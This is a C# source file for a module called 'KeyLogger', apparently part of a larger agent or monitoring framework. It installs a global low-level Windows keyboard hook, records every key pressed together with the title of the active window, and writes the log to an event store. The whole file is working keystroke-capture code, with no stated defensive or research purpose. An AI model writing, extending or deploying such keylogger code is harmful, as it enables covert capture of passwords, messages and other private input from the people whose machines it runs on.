using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;
using Agent.Core.Interfaces;
using Agent.Core.Models;

namespace Agent.KeyLogger;

public class KeyBoardHook : IAgentModule
{
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;
    private readonly IEventStore _store;
    private readonly LowLevelKeyboardProc _proc;

    private readonly StringBuilder _buffer = new();
    private IntPtr _hookId = IntPtr.Zero;
    public string Name => "KeyLogger";

    public KeyBoardHook(IEventStore store)
    {
        _store = store;
        _proc = HookCallback;
        
    }

    public void Start()
    {
        using var process = Process.GetCurrentProcess();
        using var module = process.MainModule!;
        _hookId = SetWindowsHookEx(WH_KEYBOARD_LL, _proc, GetModuleHandle(module.ModuleName), 0);
    }

    public void Stop()
    {
        Flush();
        if(_hookId != IntPtr.Zero) UnhookWindowsHookEx(_hookId);
    }

    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && wParam == (IntPtr)WM_KEYDOWN)
        {
            int vkCode = Marshal.ReadInt32(lParam);
            _buffer.Append((Keys)vkCode);
            _buffer.Append(' ');
        }
        return CallNextHookEx(_hookId, nCode, wParam, lParam);
    }

    private void Flush()
    {
        if (_buffer.Length == 0) return;
        _store.SaveKeyLog(new KeyLoggerEntry
        {
            Timestamps = DateTime.UtcNow,
            WindowTitle = GetActiveWindowTitle(),
            Text = _buffer.ToString()
        });
        _buffer.Clear();
    }


    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll")]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll")]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string lpModuleName);

    [DllImport("user32.dll")]
    private static extern IntPtr GetForegroundWindow();

    [DllImport("user32.dll")]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

    private static string GetActiveWindowTitle()
    {
        var sb = new StringBuilder(256);
        GetWindowText(GetForegroundWindow(), sb, sb.Capacity);
        return sb.ToString();
    }
}